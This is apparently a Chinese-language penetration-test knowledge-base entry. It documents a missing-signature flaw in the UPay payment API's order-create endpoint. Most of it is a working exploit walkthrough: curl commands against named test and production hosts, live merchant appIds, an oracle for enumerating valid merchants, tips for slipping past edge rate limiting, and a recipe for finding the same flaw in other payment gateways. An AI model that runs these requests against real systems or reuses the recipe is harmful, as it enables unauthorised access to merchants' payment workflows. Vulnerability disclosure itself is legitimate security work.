# UPay 开放 API `POST /v1/api/open/order/create` 零验签零鉴权 —— 零凭据驱动任意商户建单状态机

## 一句话

`POST /v1/api/open/order/create` **在设计上就不属于 open 签名契约**：请求体里根本没有 `signature` 字段，也不要求任何 token / Bearer / Cookie。只要填齐 5 个业务字段，请求就穿越全部结构校验 → 按 `appId` 查商户表 → 直接进入业务分支（余额 / 限额 / 收款地址）。`appId` 决定打哪个商户，`merchantOrderNo`、`chainType`、`fiatAmount` 全由请求者控制。

## 与同产品其它端点的区分（关键，别混用条目）

| 端点 | 行为 | 判据 |
|---|---|---|
| `order/queryall`、`withdraw/apply`、`ramp/apply` | 验签求值点**存在**，只是排在查商户之后 | 真实 appId → `10009 Invalid signature`（≈113B）；随机 appId → `20003 Merchant not exist`（≈114B） |
| `order/create`（本条） | 验签求值点**不存在** | 商户命中后**从不出现 10009**，直接进 `20012` / `20029` / `20018` |

定性差异不是"10009 出现得晚"，而是 **10009 永不存在**。前端契约（离线 bundle 里 `createOrder` 的提交体）本身就不带 `signature`，与该行为一致 ⇒ 这是设计缺陷，不是配置疏漏。

## 前置条件

- 可达 `https://api-test.upay.ink`（prod 对应 `https://api.upay.ink`）。
- **零账号、零 Cookie、零 token、零 appSecret、零 signature**，不需要 `X-Captcha-Result`（该头只在 `/v1/api/open/auth/*` 参与）。
- 一个**真实存在**的商户 `appId`（≥8 字符）：
  - api-test 实测有效值：`GbuOVtKF`
  - prod 实测有效值：`joz4QnND`
  - 换环境/换站点时必须先用 `order/queryall` 的 10009-vs-20003 oracle 判定存在性（见 kb `upay-open-api-order-queryall-appid-existence-oracle-before-s`），**不要盲猜**。
- 网络：`curl --noproxy '*'` 直连。走平台代理会被改写 / 不录制 → 假阴性。prod 若边缘不稳可 `--resolve <host>:443:<edge_ip>` 钉 CloudFront 边缘（不改系统 DNS、不直连源站）。
- 节奏：串行 ≥2s/发，避免触发边缘统一拦截层（403 / 919）。

## 请求契约（前端真实提交体）

```json
{
  "appId": "<8位商户appId>",
  "merchantOrderNo": "<≥14 字符，23 位形如 CSH20261113040446Z15169 可过>",
  "chainType": 1,
  "fiatCurrency": "1",
  "fiatAmount": "1",
  "isAdmin": true
}
```

- `isAdmin: true` 由前端拦截器自动拼上，服务端照收 —— 同样是客户端可控字段。
- **没有 `signature`**，也不需要任何鉴权头。
- 成功路径前端会消费 `payUrl` / `address` / `expiredAt` / `orderNo` / `crypto` / `redirectUrl`。

## 复现步骤（逐层只补一个字段，每步记录回显）

```bash
T='https://api-test.upay.ink'          # prod 换 https://api.upay.ink
J='Content-Type: application/json'
R=(--noproxy '*' -sS -k -m 20 -H "$J" -X POST)

# ── 步骤 0：阳性对照（必做）
#   排除"全站异常 / 边缘层伪造 200"，否则后面所有 200 都不可信
curl --noproxy '*' -sS -k "https://api-test.upay.ink/v1/api/open/systemconfig/list"
#   期望 200/146B: {"code":"1","message":"success","data":[{"name":"siteName","value":"UPay","group":"site"}],"requestId":"..."}

# ── 步骤 1：只给 appId → 进入字段结构校验层（L1）
curl "${R[@]}" "$T/v1/api/open/order/create" -d '{"appId":"GbuOVtKF"}'
#   200/161B {"code":"10000","message":"Bad request","data":"MerchantOrderNo must be at least 14 characters in length"}

# ── 步骤 2：+merchantOrderNo → L2 chainType 取值域
curl "${R[@]}" "$T/v1/api/open/order/create" \
  -d '{"appId":"GbuOVtKF","merchantOrderNo":"CSH20261113040446Z15169","chainType":1}'
#   200/137B {"code":"10000","data":"ChainType must be one of [1 2 3]"}
#   ⇒ 该端点 chainType 取值域是 [1 2 3]（注意：withdraw/apply 是 [1 2]，别混）

# ── 步骤 3：+chainType:1 → L4 fiatAmount
curl "${R[@]}" "$T/v1/api/open/order/create" \
  -d '{"appId":"GbuOVtKF","merchantOrderNo":"CSH20261113040446Z15169","chainType":1}'
#   200/135B {"code":"10000","data":"FiatAmount is a required field"}

# ── 步骤 4【核心】：补齐 5 字段，仍无 signature、无任何鉴权头
curl "${R[@]}" "$T/v1/api/open/order/create" \
  -d '{"appId":"GbuOVtKF","merchantOrderNo":"CSH20261113040446Z15169","chainType":1,"fiatCurrency":"1","fiatAmount":"1"}'
#   200/116B {"code":"20012","message":"Insufficient balance","data":null,"requestId":"..."}
#   ⇒ 已越过全部结构校验 + 命中商户查库 + 进入业务层余额判定。全程无 10009。

# ── 步骤 5【阴性分叉】：与步骤 4 逐字段相同，仅 appId 换随机 8 位
curl "${R[@]}" "$T/v1/api/open/order/create" \
  -d '{"appId":"zz9q8w7e","merchantOrderNo":"CSH20261113040446Z15169","chainType":1,"fiatCurrency":"1","fiatAmount":"1"}'
#   200/114B {"code":"20003","message":"Merchant not exist","data":null,"requestId":"..."}
#   ⇒ 两响应唯一差异是 appId，业务码由 20012 变 20003 ⇒ appId 确实进了查库且命中可区分

# ── 步骤 6：业务分支探针（证明状态机可继续推动）
curl "${R[@]}" "$T/v1/api/open/order/create" \
  -d '{"appId":"GbuOVtKF","merchantOrderNo":"CSH20261113040446Z15169","chainType":1,"fiatCurrency":"1","fiatAmount":"-1"}'
#   200/113B {"code":"20029","message":"Amount over limit"}
curl "${R[@]}" "$T/v1/api/open/order/create" \
  -d '{"appId":"GbuOVtKF","merchantOrderNo":"CSH20261113040446Z15169","chainType":1,"fiatCurrency":"1","fiatAmount":"0.01"}'
#   200/113B {"code":"20029","message":"Amount over limit"}   # 限额由商户侧配置，非端点自身硬编码
curl "${R[@]}" "$T/v1/api/open/order/create" \
  -d '{"appId":"GbuOVtKF","merchantOrderNo":"CSH52026111304072427277","chainType":3,"fiatCurrency":"1","fiatAmount":"1"}'
#   200/122B {"code":"20018","message":"Require collection address"}
#   ⇒ chainType=3 分支不先判余额，是拿 orderNo 的最短下一跳

# ── 步骤 7：同单号重放（判断是否落单）
#   同体重放同一 merchantOrderNo → 仍 20012，无 "already exists" 回显 ⇒ 未落单
```

## 判据

| 响应 | 含义 |
|---|---|
| `20012 Insufficient balance` | **命中**：已进商户业务层，零验签成立 |
| `20029 Amount over limit` | **命中**：已进业务层，金额被商户限额拦下 |
| `20018 Require collection address` | **命中**：已进业务层（`chainType=3` 分支） |
| `20003 Merchant not exist` | appId 不存在（阴性分叉，用来反证上者是真实查库） |
| `10000 Bad request` + `data:"<字段文案>"` | 结构层未过，与漏洞无关，按文案补下一个字段 |
| `10009 Invalid signature` | **本条不会出现**；若出现说明打到了别的端点，或产品已修复 |

single-shot 无法定性时重复 2–3 次，取一致结果。

## 失败时的常见原因

1. **走代理**：平台 mitm 代理 / 对端边缘会改写响应、TLS EOF 或直接 403 → 全盘阴性。必须 `--noproxy '*'`（python 用 `requests(trust_env=False)` / `urllib ProxyHandler({})`）。
2. **请求过快**：>1 req/s 连续打触发边缘统一拦截层，返回 403 或 919 页面（非 JSON）→ 会被误判成"不存在/被拦"。降到 ≥2–3s。
3. **appId 猜错**：`20003` 只说明这个 appId 不在**当前环境**的商户表里。prod 与 api-test 商户表彼此独立，同一 appId 两端结论相反是正常现象，别当偶发。
4. **appId 长度 <8**：返回 `10000 "AppId must be at least 8 characters in length"`，属结构错误，不能计入存在性判定。
5. **把 `10000` 当成缺陷**：字段文案只证明字段被消费，不证明验签缺失。真正的判据是"补齐字段后落到业务码且全程无 10009"。
6. **chainType 取值域记错**：本端点是 `[1 2 3]`，`withdraw/apply` 是 `[1 2]`。抄错会误判成端点不可用。
7. **误信前端 `isAdmin`**：该字段只是被服务端照收，不要据它与否判断权限，权限判据只看业务码。
8. **把"没拿到 orderNo"当成"漏洞不成立"**：`20012` / `20018` 都发生在 orderNo 生成之前，本层结论是"零凭据可驱动到业务分支"，不是"匿名建单成功"。

## 影响与边界

**成立的部分**
1. 零凭据：无需 appSecret、无需 signature、无需 token/Bearer、无需 Cookie、无需 Turnstile 头。
2. 可控维度：`appId` 选目标商户（可先用 queryall 的 10009-vs-20003 oracle 枚举出有效 appId）；`merchantOrderNo`、`chainType(1/2/3)`、`fiatAmount` 全由请求者控制。
3. 该端点是一条**完整的建单写面**（业务分支序列 `结构10000 → 20003 → 20012 → 20029 → 20018`），零凭据即可推动他人商户的建单状态机。

**未成立 / 不主张的部分（也是只报 medium 的理由）**
- 未取得任何非空 `orderNo` / `payUrl` / `address` / `expiredAt`：`20012`（余额不足）与 `20018`（要收款地址）都发生在 orderNo 生成之前 ⇒ **"匿名建单成功"与"零鉴权回读他人订单"两跳均未实现**，不主张数据读取或资金影响。
- 未付款、未调 `order/submit`（该路由在 prod/api-test 均未注册，见 kb negative `upay-收银台-createlossorder-指向的-post-v1-api-open-order-submit`）、未调任何提现/充值端点。
- 全程未在 prod 做任何写入。

**安全的收尾姿势**：点值抽样、单入口 ≤20 发、不付款、不批量、验证完即停。写面探测的中单号用明显可识别的探针串（如 `CSH2026...`），便于事后在商户侧辨认。

## 关键观测值（可能随商户/环境轮换，仅供交叉核对）

- api-test 有效 appId：`GbuOVtKF`；prod 有效 appId：`joz4QnND`
- 20012 响应体：`{"code":"20012","message":"Insufficient balance","data":null,"requestId":"req-..."}`（≈116B）
- 20003 响应体：`{"code":"20003","message":"Merchant not exist","data":null,"requestId":"req-..."}`（≈114B）
- 20029：≈113B；20018：≈122B
- 响应 `Content-Type: application/json; charset=utf-8`，均为 Go 源站 JSON 体；全程 0 次 403/919
- 前端契约来源：离线落盘 bundle 中 `p__payment__Index.chunk.js` 的 `createOrder`

## 通用识别口诀（同族支付网关建单端点）

建单端点是否真的验签，用三问快速定性：
1. 前端 bundle 里的提交体**有没有 signature**？没有 ⇒ 大概率服务端也不验。
2. 补齐业务字段后，响应落在**业务码**（余额/限额/库存）还是**签名码**？
3. 与同族查询端点对比：查询端点回 `Invalid signature`、建单端点从不回 ⇒ 建单端点独立不验签，且通常落在写面，危害高于查询 oracle。